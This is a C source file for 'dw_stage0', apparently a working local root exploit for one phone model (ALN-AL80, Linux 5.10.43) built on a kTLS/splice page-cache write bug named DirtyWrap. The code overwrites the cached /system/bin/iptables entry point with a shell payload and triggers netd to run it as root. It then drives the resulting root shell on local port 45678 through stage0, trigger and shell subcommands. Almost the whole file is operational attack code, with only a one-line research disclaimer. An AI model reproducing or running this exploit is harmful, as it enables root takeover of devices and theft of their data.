// SPDX-License-Identifier: MIT
/*
 * dw_stage0.c -- DirtyWrap (CVE-2026-145930) stage-0 helper for ALN-AL80
 *                (Linux 5.10.43, HarmonyOS 4.2.0.226)
 *
 * Uses the 5.10 kTLS page-cache write primitive (dirtywrap_510.c) to patch the
 * page cache of /system/bin/iptables at its ELF entry with a 1028-byte netd
 * shell payload, then makes netd re-fork iptables-restore (uid 0, u:r:netd:s0)
 * which executes the payload and listens on 127.0.0.1:45678.
 *
 * Subcommands:
 *   stage0            snapshot + patch /system/bin/iptables page cache
 *   trigger [cmd...]  run trigger command(s), wait for 127.0.0.1:45678, run id
 *   shell <cmd...>    run one command through the netd-domain root shell
 *   status            show target/snapshot/listener state
 *   restore           write original bytes back into the page cache
 *
 * For authorized security research on devices you own.
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <unistd.h>

#include "netd_payload.h"

#ifndef SOL_TLS
#define SOL_TLS 282
#endif
#ifndef TLS_TX
#define TLS_TX 1
#endif
#ifndef TCP_ULP
#define TCP_ULP 31
#endif
#ifndef SPLICE_F_MORE
#define SPLICE_F_MORE 4
#endif

#define PAGE_SZ 4096
#define PORT_45678 45678
#define TARGET_PATH "/system/bin/iptables"
#define SNAP_DIR "/data/local/tmp/dwroot"
#define SNAP_DATA SNAP_DIR "/iptables.orig"
#define SNAP_META SNAP_DIR "/iptables.meta"

static const uint8_t kCryptoInfo[40] = { 0x03, 0x03, 0x33 };

/* ------------------------------------------------------------------ */
/* kTLS + DirtyWrap write primitive (same as dirtywrap_510.c)          */
/* ------------------------------------------------------------------ */

static int tls_sock_open(void)
{
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) { perror("socket"); return -1; }
    struct sockaddr_in sa;
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (bind(fd, (struct sockaddr *)&sa, sizeof(sa)) < 0) { perror("bind"); close(fd); return -1; }
    socklen_t sl = sizeof(sa);
    if (getsockname(fd, (struct sockaddr *)&sa, &sl) < 0) { perror("getsockname"); close(fd); return -1; }
    if (connect(fd, (struct sockaddr *)&sa, sizeof(sa)) < 0) { perror("connect"); close(fd); return -1; }
    if (setsockopt(fd, SOL_TCP, TCP_ULP, "tls", 4) < 0) {
        fprintf(stderr, "[-] TCP_ULP tls: %s\n", strerror(errno));
        close(fd); return -1;
    }
    if (setsockopt(fd, SOL_TLS, TLS_TX, kCryptoInfo, sizeof(kCryptoInfo)) < 0) {
        fprintf(stderr, "[-] TLS_TX: %s\n", strerror(errno));
        close(fd); return -1;
    }
    return fd;
}

static void tls_drain(int fd)
{
    uint8_t buf[65536];
    while (recv(fd, buf, sizeof(buf), MSG_DONTWAIT) > 0) {}
}

static int dw_chunk(int tls_fd, int file_fd, off_t foff, const uint8_t *data, size_t n)
{
    int pfd[2];
    if (pipe(pfd) < 0) { perror("pipe"); return -1; }
    loff_t off = (loff_t)foff;
    ssize_t r = splice(file_fd, &off, pfd[1], NULL, n, 0);
    if (r != (ssize_t)n) {
        fprintf(stderr, "[-] splice(file->pipe) off=0x%llx n=%zu: %s\n",
                (unsigned long long)foff, n, r < 0 ? strerror(errno) : "short");
        close(pfd[0]); close(pfd[1]); return -1;
    }
    r = splice(pfd[0], NULL, tls_fd, NULL, n, SPLICE_F_MORE);
    if (r != (ssize_t)n) {
        fprintf(stderr, "[-] splice(pipe->ktls) n=%zu: %s\n", n,
                r < 0 ? strerror(errno) : "short");
        close(pfd[0]); close(pfd[1]); return -1;
    }
    r = send(tls_fd, data, n, MSG_MORE);
    if (r != (ssize_t)n) {
        fprintf(stderr, "[-] send(payload) n=%zu: %s\n", n, r < 0 ? strerror(errno) : "short");
        close(pfd[0]); close(pfd[1]); return -1;
    }
    if (send(tls_fd, "Z", 1, 0) < 0) perror("send(flush)");
    tls_drain(tls_fd);
    close(pfd[0]); close(pfd[1]);

    uint8_t *chk = malloc(n);
    if (!chk) return -1;
    ssize_t got = pread(file_fd, chk, n, foff);
    int ok = (got == (ssize_t)n) && (memcmp(chk, data, n) == 0);
    free(chk);
    return ok ? 0 : -1;
}

static int dw_write_file(int file_fd, off_t foff, const uint8_t *data, size_t len)
{
    int tls = tls_sock_open();
    if (tls < 0) return -1;
    size_t pos = 0;
    int rc = 0;
    while (pos < len) {
        size_t pageleft = PAGE_SZ - (((size_t)foff + pos) & (PAGE_SZ - 1));
        size_t n = len - pos;
        if (n > pageleft) n = pageleft;
        int ok = 0;
        for (int attempt = 0; attempt < 8 && !ok; attempt++) {
            if (dw_chunk(tls, file_fd, foff + (off_t)pos, data + pos, n) == 0) ok = 1;
        }
        if (!ok) { fprintf(stderr, "[-] write failed at 0x%zx\n", (size_t)foff + pos); rc = -1; break; }
        pos += n;
    }
    close(tls);
    return rc;
}

/* ------------------------------------------------------------------ */
/* ELF entry parsing                                                   */
/* ------------------------------------------------------------------ */

static int elf_entry_offset(const char *path, unsigned long *out_off)
{
    int fd = open(path, O_RDONLY);
    if (fd < 0) return -1;
    unsigned char h[64];
    if (pread(fd, h, sizeof(h), 0) != (ssize_t)sizeof(h)) { close(fd); return -1; }
    if (h[0] != 0x7f || h[1] != 'E' || h[2] != 'L' || h[3] != 'F' || h[4] != 2 || h[5] != 1) { close(fd); return -1; }
    uint16_t machine, phentsize, phnum;
    uint64_t entry, phoff;
    memcpy(&machine, h + 18, 2);
    memcpy(&entry, h + 24, 8);
    memcpy(&phoff, h + 32, 8);
    memcpy(&phentsize, h + 54, 2);
    memcpy(&phnum, h + 56, 2);
    if (machine != 183) { close(fd); return -1; }
    unsigned char ph[56];
    for (int i = 0; i < phnum; i++) {
        if (pread(fd, ph, sizeof(ph), (off_t)(phoff + (uint64_t)i * phentsize)) != (ssize_t)sizeof(ph)) break;
        uint32_t ptype, pflags;
        uint64_t poff, pvaddr, pfilesz;
        memcpy(&ptype, ph, 4);
        memcpy(&pflags, ph + 4, 4);
        memcpy(&poff, ph + 8, 8);
        memcpy(&pvaddr, ph + 16, 8);
        memcpy(&pfilesz, ph + 32, 8);
        if (ptype != 1 || !(pflags & 1)) continue;
        if (entry >= pvaddr && entry < pvaddr + pfilesz) {
            *out_off = (unsigned long)(poff + (entry - pvaddr));
            close(fd);
            return 0;
        }
    }
    close(fd);
    return -1;
}

/* ------------------------------------------------------------------ */
/* snapshot                                                            */
/* ------------------------------------------------------------------ */

static int snap_save(const char *path, unsigned long off, const uint8_t *orig, size_t len)
{
    mkdir(SNAP_DIR, 0700);
    FILE *f = fopen(SNAP_DATA, "wb");
    if (!f) { perror("snapshot data"); return -1; }
    fwrite(orig, 1, len, f);
    fclose(f);
    FILE *m = fopen(SNAP_META, "w");
    if (!m) { perror("snapshot meta"); return -1; }
    fprintf(m, "%s %lx %zu\n", path, off, len);
    fclose(m);
    return 0;
}

static int snap_load(const char *path, unsigned long *off, uint8_t *orig, size_t maxlen, size_t *len)
{
    FILE *m = fopen(SNAP_META, "r");
    if (!m) return -1;
    char sp[256];
    unsigned long so;
    unsigned long sl;
    if (fscanf(m, "%255s %lx %lu", sp, &so, &sl) != 3) { fclose(m); return -1; }
    fclose(m);
    if (strcmp(sp, path) != 0 || sl > maxlen) return -1;
    FILE *f = fopen(SNAP_DATA, "rb");
    if (!f) return -1;
    size_t got = fread(orig, 1, sl, f);
    fclose(f);
    if (got != sl) return -1;
    *off = so;
    *len = sl;
    return 0;
}

/* ------------------------------------------------------------------ */
/* network helper                                                      */
/* ------------------------------------------------------------------ */

static int connect_45678(int timeout_ms)
{
    int s = socket(AF_INET, SOCK_STREAM, 0);
    if (s < 0) return -1;
    struct timeval tv;
    tv.tv_sec = timeout_ms / 1000;
    tv.tv_usec = (timeout_ms % 1000) * 1000;
    setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    setsockopt(s, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
    struct sockaddr_in a;
    memset(&a, 0, sizeof(a));
    a.sin_family = AF_INET;
    a.sin_port = htons(PORT_45678);
    a.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (connect(s, (struct sockaddr *)&a, sizeof(a)) < 0) { close(s); return -1; }
    return s;
}

static int run_remote(int s, const char *cmd, int wait_ms)
{
    char line[1024];
    snprintf(line, sizeof(line), "echo __DW_START__; %s; echo __DW_END__\n", cmd);
    if (send(s, line, strlen(line), 0) < 0) { perror("send"); return -1; }
    char buf[8192];
    char acc[16384];
    size_t acc_len = 0;
    acc[0] = 0;
    struct timeval tv;
    tv.tv_sec = wait_ms / 1000;
    tv.tv_usec = (wait_ms % 1000) * 1000;
    setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    for (;;) {
        ssize_t n = recv(s, buf, sizeof(buf) - 1, 0);
        if (n <= 0) break;
        if (acc_len + (size_t)n < sizeof(acc) - 1) {
            memcpy(acc + acc_len, buf, (size_t)n);
            acc_len += (size_t)n;
            acc[acc_len] = 0;
        }
        if (strstr(acc, "__DW_END__")) break;
    }
    if (acc_len == 0) { fprintf(stderr, "[-] no response\n"); return -1; }
    printf("%s", acc);
    if (acc[acc_len - 1] != '\n') printf("\n");
    return 0;
}

/* ------------------------------------------------------------------ */
/* commands                                                            */
/* ------------------------------------------------------------------ */

static int cmd_stage0(void)
{
    struct utsname u;
    if (uname(&u) != 0) { perror("uname"); return 1; }
    printf("[i] kernel: %s %s  uid=%d euid=%d\n", u.release, u.machine, getuid(), geteuid());

    unsigned long off = 0;
    if (elf_entry_offset(TARGET_PATH, &off) != 0) {
        fprintf(stderr, "[-] cannot parse ELF entry of %s\n", TARGET_PATH);
        return 1;
    }
    if (off % PAGE_SZ != 0) {
        fprintf(stderr, "[-] entry offset 0x%lx is not page aligned; payload is page-relative, refusing\n", off);
        return 1;
    }
    printf("[*] target: %s  e_entry file offset 0x%lx (page aligned)\n", TARGET_PATH, off);

    if (kNetdPayloadLen > PAGE_SZ) { fprintf(stderr, "[-] payload too large\n"); return 1; }

    int fd = open(TARGET_PATH, O_RDONLY);
    if (fd < 0) { fprintf(stderr, "[-] open %s: %s\n", TARGET_PATH, strerror(errno)); return 1; }

    uint8_t cur[PAGE_SZ];
    if (pread(fd, cur, kNetdPayloadLen, (off_t)off) != (ssize_t)kNetdPayloadLen) {
        fprintf(stderr, "[-] pread target: %s\n", strerror(errno));
        close(fd); return 1;
    }

    uint8_t snap[PAGE_SZ];
    unsigned long snap_off = 0;
    size_t snap_len = 0;
    int have_snap = (snap_load(TARGET_PATH, &snap_off, snap, sizeof(snap), &snap_len) == 0);

    if (memcmp(cur, kNetdPayload, kNetdPayloadLen) == 0) {
        printf("[i] page cache already contains the payload\n");
        if (!have_snap) printf("[!] no snapshot on disk; reboot to reset page cache\n");
        close(fd);
        return 0;
    }
    if (!have_snap || snap_len != kNetdPayloadLen || snap_off != off || memcmp(cur, snap, kNetdPayloadLen) != 0) {
        if (snap_save(TARGET_PATH, off, cur, kNetdPayloadLen) != 0) { close(fd); return 1; }
        printf("[*] snapshot saved (%u bytes) -> %s\n", kNetdPayloadLen, SNAP_DATA);
    } else {
        printf("[*] reusing existing snapshot %s\n", SNAP_DATA);
    }

    printf("[*] writing %u bytes payload into page cache of %s @ 0x%lx\n", kNetdPayloadLen, TARGET_PATH, off);
    if (dw_write_file(fd, (off_t)off, kNetdPayload, kNetdPayloadLen) != 0) {
        fprintf(stderr, "[-] DirtyWrap write failed\n");
        close(fd); return 1;
    }

    uint8_t rb[PAGE_SZ];
    if (pread(fd, rb, kNetdPayloadLen, (off_t)off) != (ssize_t)kNetdPayloadLen ||
        memcmp(rb, kNetdPayload, kNetdPayloadLen) != 0) {
        fprintf(stderr, "[-] verification failed\n");
        close(fd); return 1;
    }
    printf("[+] page cache patched and verified (readback via O_RDONLY fd)\n");
    close(fd);
    return 0;
}

static const char *kTriggers[] = {
    "cmd netpolicy set restrict-background false",
    "cmd netpolicy set restrict-background true",
    "svc wifi disable",
    "sleep 1",
    "svc wifi enable",
};

static int cmd_trigger(int argc, char **argv)
{
    int s = connect_45678(200);
    if (s >= 0) {
        printf("[i] listener already up on 127.0.0.1:%d\n", PORT_45678);
        run_remote(s, "id; cat /proc/self/attr/current; getenforce", 2000);
        close(s);
        return 0;
    }

    if (argc > 2) {
        /* custom trigger command(s) */
        for (int i = 2; i < argc; i++) {
            printf("[*] trigger: %s\n", argv[i]);
            int rc = system(argv[i]);
            (void)rc;
            usleep(900 * 1000);
            s = connect_45678(300);
            if (s >= 0) break;
        }
    } else {
        int n = (int)(sizeof(kTriggers) / sizeof(kTriggers[0]));
        for (int round = 0; round < 6; round++) {
            for (int i = 0; i < n && s < 0; i++) {
                printf("[*] trigger: %s\n", kTriggers[i]);
                int rc = system(kTriggers[i]);
                (void)rc;
                usleep(900 * 1000);
                s = connect_45678(300);
            }
            if (s >= 0) break;
        }
    }
    if (s < 0) {
        fprintf(stderr, "[-] listener 127.0.0.1:%d did not come up (try triggering netd again; check ps -AZ | grep iptables)\n", PORT_45678);
        return 1;
    }
    printf("[+] netd root shell is up on 127.0.0.1:%d\n", PORT_45678);
    run_remote(s, "id; cat /proc/self/attr/current; getenforce", 2000);
    close(s);
    return 0;
}

static int cmd_shell(int argc, char **argv)
{
    int s = connect_45678(1500);
    if (s < 0) {
        fprintf(stderr, "[-] cannot connect to 127.0.0.1:%d (run stage0/trigger first)\n", PORT_45678);
        return 1;
    }
    if (argc > 2) {
        char line[4096];
        size_t len = 0;
        for (int i = 2; i < argc && len < sizeof(line) - 2; i++) {
            len += (size_t)snprintf(line + len, sizeof(line) - len, "%s%s", i > 2 ? " " : "", argv[i]);
        }
        int rc = run_remote(s, line, 4000);
        close(s);
        return rc == 0 ? 0 : 1;
    }
    /* relay stdin -> socket, socket -> stdout */
    fd_set rfds;
    char b[4096];
    for (;;) {
        FD_ZERO(&rfds);
        FD_SET(0, &rfds);
        FD_SET(s, &rfds);
        int maxfd = s > 0 ? s : 0;
        if (select(maxfd + 1, &rfds, NULL, NULL, NULL) < 0) break;
        if (FD_ISSET(0, &rfds)) {
            ssize_t n = read(0, b, sizeof(b));
            if (n <= 0) break;
            if (send(s, b, (size_t)n, 0) < 0) break;
        }
        if (FD_ISSET(s, &rfds)) {
            ssize_t n = recv(s, b, sizeof(b), 0);
            if (n <= 0) break;
            fwrite(b, 1, (size_t)n, stdout);
            fflush(stdout);
        }
    }
    close(s);
    return 0;
}

static int cmd_restore(void)
{
    unsigned long off = 0;
    uint8_t snap[PAGE_SZ];
    size_t snap_len = 0;
    if (snap_load(TARGET_PATH, &off, snap, sizeof(snap), &snap_len) != 0) {
        fprintf(stderr, "[-] no snapshot to restore\n");
        return 1;
    }
    int fd = open(TARGET_PATH, O_RDONLY);
    if (fd < 0) { perror("open target"); return 1; }
    uint8_t rb[PAGE_SZ];
    if (pread(fd, rb, snap_len, (off_t)off) != (ssize_t)snap_len) { perror("pread"); close(fd); return 1; }
    if (memcmp(rb, snap, snap_len) == 0) {
        printf("[i] page cache already contains original bytes\n");
        close(fd);
        return 0;
    }
    printf("[*] restoring %zu original bytes at 0x%lx\n", snap_len, off);
    if (dw_write_file(fd, (off_t)off, snap, snap_len) != 0) {
        fprintf(stderr, "[-] restore write failed\n");
        close(fd); return 1;
    }
    if (pread(fd, rb, snap_len, (off_t)off) != (ssize_t)snap_len || memcmp(rb, snap, snap_len) != 0) {
        fprintf(stderr, "[-] restore verification failed\n");
        close(fd); return 1;
    }
    printf("[+] page cache restored to original bytes\n");
    close(fd);
    return 0;
}

static int cmd_status(void)
{
    unsigned long off = 0;
    if (elf_entry_offset(TARGET_PATH, &off) == 0)
        printf("[i] %s e_entry file offset 0x%lx\n", TARGET_PATH, off);
    int fd = open(TARGET_PATH, O_RDONLY);
    if (fd >= 0) {
        uint8_t cur[PAGE_SZ];
        if (pread(fd, cur, kNetdPayloadLen, (off_t)off) == (ssize_t)kNetdPayloadLen) {
            if (memcmp(cur, kNetdPayload, kNetdPayloadLen) == 0) printf("[i] page cache: PAYLOAD present\n");
            else {
                uint8_t snap[PAGE_SZ]; unsigned long so; size_t sl;
                if (snap_load(TARGET_PATH, &so, snap, sizeof(snap), &sl) == 0 && memcmp(cur, snap, sl) == 0)
                    printf("[i] page cache: original bytes\n");
                else printf("[i] page cache: unknown content\n");
            }
        }
        close(fd);
    }
    int s = connect_45678(300);
    if (s >= 0) { printf("[i] listener 127.0.0.1:%d: UP\n", PORT_45678); close(s); }
    else printf("[i] listener 127.0.0.1:%d: down\n", PORT_45678);
    return 0;
}

static void usage(const char *p)
{
    fprintf(stderr,
        "dw_stage0 -- DirtyWrap stage0 (netd root shell) for ALN-AL80 5.10.43\n"
        "usage:\n"
        "  %s stage0                  patch /system/bin/iptables page cache\n"
        "  %s trigger [cmd ...]       trigger netd re-exec of iptables-restore, wait for 45678\n"
        "  %s shell [cmd ...]         run command in netd-domain root shell\n"
        "  %s status                  show target/snapshot/listener state\n"
        "  %s restore                 restore original bytes into page cache\n",
        p, p, p, p, p);
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc < 2) { usage(argv[0]); return 2; }
    if (!strcmp(argv[1], "stage0")) return cmd_stage0();
    if (!strcmp(argv[1], "trigger")) return cmd_trigger(argc, argv);
    if (!strcmp(argv[1], "shell")) return cmd_shell(argc, argv);
    if (!strcmp(argv[1], "status")) return cmd_status();
    if (!strcmp(argv[1], "restore")) return cmd_restore();
    usage(argv[0]);
    return 2;
}
